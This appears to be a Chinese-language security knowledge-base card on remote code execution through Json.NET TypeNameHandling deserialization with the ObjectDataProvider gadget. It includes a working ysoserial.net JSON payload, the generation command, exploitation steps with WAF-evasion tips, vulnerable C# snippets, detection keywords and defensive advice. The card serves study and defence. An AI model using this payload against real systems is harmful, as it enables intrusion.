---
id: web-dotnet-deser-json-net-typenamehandling-objectdataprovider-rce
title: Json.NET TypeNameHandling 非 None + ObjectDataProvider：$type 实例化 Process 并反射调用 Start 执行命令
type: scenario
domain: web
path: web/dotnet/deserialization
technique: json-net-typenamehandling-objectdataprovider-rce
tags:
- dotnet
- deserialization
- json.net
- newtonsoft
- typenamehandling
- objectdataprovider
- ysoserial
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V902
  verified_at: '2026-11-17T11:56:24+08:00'
  notes: 已对照原文全文与10张图片核对：TypeNameHandling 枚举值（None/Objects/Arrays/All/Auto）与图05一致；JsonSerializer 默认 _typeNameHandling=None 与图04一致；ysoserial.net json.net ODP payload 与原文逐字段一致；审计代码（JsonConvert+JsonSerializer 两种入口）与原文一致；图06 实证本地弹计算器。dedup 最高候选为 .NET fastJSON（$types，另一库）与 SolarWinds 产品卡，均非同链，新增成立。原文未给 Newtonsoft.Json 受影响版本，未设 affected_versions。未验证点：ODP 生效依赖 PresentationFramework/GAC 环境，PoC 未本机复现。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-json-net-typenamehandling-objectdataprovider-rce/
draft: false
kb_aliases:
- Newtonsoft.Json TypeNameHandling
- Json.NET $type RCE
- ObjectDataProvider json.net
- ysoserial.net -f json.net
- TypeNameHandling.All 反序列化
---

## 一句话结论

当 .NET 应用用 Json.NET（Newtonsoft.Json）反序列化外部 JSON 且 `JsonSerializerSettings.TypeNameHandling` 非 `None`（`All`/`Objects`/`Arrays`/`Auto`）时，攻击者可在 JSON 中用 `$type` 指定任意类型；把根对象设为 `System.Windows.Data.ObjectDataProvider`、`ObjectInstance` 指向 `System.Diagnostics.Process`、`MethodName=Start`、`MethodParameters=["cmd","/c ..."]`，反序列化即完成实例化并调用 `Start` 执行命令。

## 原理

- **TypeNameHandling 的语义**：Json.NET 反序列化时，若 `TypeNameHandling != None`，JSON 中 `$type` 字段会被解析为程序集限定的 .NET 类型名并由 `SerializationBinder`/反射实例化；枚举 `None=0`、`Objects=1`、`Arrays=2`、`All=3`、`Auto=4`。`JsonConvert.SerializeObject(value)` 默认 `None`；但开发者常为了“保留类型”显式设成 `All` 或 `Objects`。
- **ObjectDataProvider 是什么**：`System.Windows.Data.ObjectDataProvider`（PresentationFramework）是 WPF 的数据绑定辅助类，支持 `ObjectInstance`、`ObjectType`、`MethodName`、`MethodParameters`。反序列化设置属性时，它会对 `ObjectInstance` 调用指定方法（`MethodName`，参数为 `ArrayList`），因此可反射调用任意公共方法。
- **为什么能命令执行**：`ObjectInstance` 实例化为 `System.Diagnostics.Process`（`Start` 无参重载），`MethodParameters` 用 `System.Collections.ArrayList` 承载 `cmd`、`/c calc` 并写入 Process 的 `StartInfo` 语义（ysoserial.net 的 ObjectDataProvider 生成器负责精确构造），最终 `Start()` 启动进程。
- **为何 TypeNameHandling 危险**：`$type` 可引用 GAC 中任意可反序列化类型，包括 WPF/WinForms 的辅助类和反射调用类；Json.NET 官方文档明确警告非 `None` 时必须用自定义 `SerializationBinder` 校验类型。
- **审计要点**：搜索 `JsonConvert.DeserializeObject(...)` 与 `JsonSerializer`/`JsonSerializerSettings`，检查 `TypeNameHandling` 是否为 `None`；`JsonSerializer.CreateDefault()` 默认 `None`，但被手工改为 `All/Objects` 即中招。反序列化入口包括 API 请求体、Cookie、配置、消息队列与文件。

## 触发条件

- .NET 应用反序列化攻击者可控 JSON，且 `TypeNameHandling` 为 `All`/`Objects`/`Arrays`/`Auto` 之一（直接设置或在 `JsonSerializerSettings` 中配置）。
- 未设置有效的自定义 `SerializationBinder` 白名单，或 binder 可绕过。
- 目标 classpath/GAC 存在 `PresentationFramework`（ObjectDataProvider）与 `System`（Process），Windows 上的 WPF/.NET Framework 应用通常具备；.NET Core 默认不含 WPF，需要引用。
- 反序列化结果会在服务端即时处理（属性赋值即触发 ODP 方法调用，无需后续业务逻辑）。

## 利用步骤

1. 定位反序列化入口：请求体/参数被 `JsonConvert.DeserializeObject(input, new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.All })` 或 `JsonSerializer.TypeNameHandling = ...` 处理；从报错、响应差异或源码审计确认。
2. 用 ysoserial.net 生成 payload：`ysoserial.exe -g ObjectDataProvider -f json.net -c "命令"`。
3. 构造最小 JSON：根对象 `$type` 为 ObjectDataProvider，`ObjectInstance.$type` 为 `System.Diagnostics.Process, System`，`MethodParameters` 为 `{"$type":"System.Collections.ArrayList, mscorlib","$values":["cmd","/c whoami"]}`，`MethodName":"Start"`。
4. 发送到入口；目标反序列化时实例化并调用，命令执行。
5. 验证副作用/DNSlog；若被 WAF 拦截 `$type`，尝试大小写/Unicode 转义或换 `ObjectType` 形式、其他 gadget（TypeConfuseDelegate、GetterSecurityException 等）。
6. 审计/修复：把 `TypeNameHandling` 改回 `None`；必须保留类型信息时使用严格 `SerializationBinder` 白名单。

## PoC

ysoserial.net 生成的 json.net payload（原文）：

```json
{
    "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
    "MethodName": "Start",
    "MethodParameters": {
        "$type": "System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
        "$values": ["cmd", "/c calc"]
    },
    "ObjectInstance": {
        "$type": "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
    }
}
```

易受攻击的调用方式（审计特征）：

```csharp
// JsonConvert 入口
JsonConvert.DeserializeObject(File.ReadAllText("1.json"),
    new JsonSerializerSettings() { TypeNameHandling = TypeNameHandling.All });

// JsonSerializer 入口
var s = JsonSerializer.CreateDefault();
s.TypeNameHandling = TypeNameHandling.All;
s.Deserialize(new JsonTextReader(new StreamReader("1.json")));
```

原文在本地 demo 上运行后弹出计算器。

## 变体与关联

- 关联 [[web-dotnet-deser-breeze-cve-2017-9424-saveoptions-tag-objectdataprovider]]：真实产品案例，Breeze 默认 `TypeNameHandling.Objects` 且 `saveOptions.Tag` 为 object，形成完整 HTTP 链。
- 关联 [[web-dotnet-deser-ajaxpro-cve-2021-23758-objectdataprovider]]、[[web-dotnet-deser-xmlserializer-type-expandedwrapper-xamlreader-odp]]：其他入口使用 ObjectDataProvider gadget 的案例。
- 关联 [[web-dotnet-deser-solarwinds-arm-iformtemplate-typenamehandling]]、[[web-dotnet-deser-solarwinds-orion-actionpluginbaseview-typenamehandling]]、[[web-dotnet-deser-servicehandler-typenamehandling]]：产品侧 TypeNameHandling 配置错误的实例。
- 变体：白名单/黑名单存在时的绕过，如 [[web-dotnet-deser-json-net-serializationbinder-whitelist-bypass]]；其他 gadget 还有 TypeConfuseDelegate、GetterSecurityException、TextFormattingRunProperties 等。
- 变体：`$type` 可放进数组元素（`TypeNameHandling.Arrays`）或嵌套属性（`Objects`），不一定是根对象。
- 边界：`TypeNameHandling=None`、严格类型 binder、或运行环境缺少 PresentationFramework/System 程序集时，本链不成立。

## 检测与防御

- 检测：HTTP 请求体/日志出现 `$type` 字段尤其含 `ObjectDataProvider`、`Process`、`ArrayList`、`PresentationFramework`、`System.Windows.Data`；反序列化相关异常；进程创建异常。
- 防御：一律 `TypeNameHandling.None`；确需多态时使用严格的 `SerializationBinder` 白名单（只允许业务 DTO 的具体程序集与类型名），不要仅靠关键字黑名单。
- 升级 Json.NET 并关注其安全公告；对不可信 JSON 增加 schema 校验；WAF 仅作辅助，不能替代代码层修复。
- 代码审计：全局搜索 `TypeNameHandling`、`JsonConvert.DeserializeObject`、`JsonSerializer`，逐处确认输入来源与绑定器。
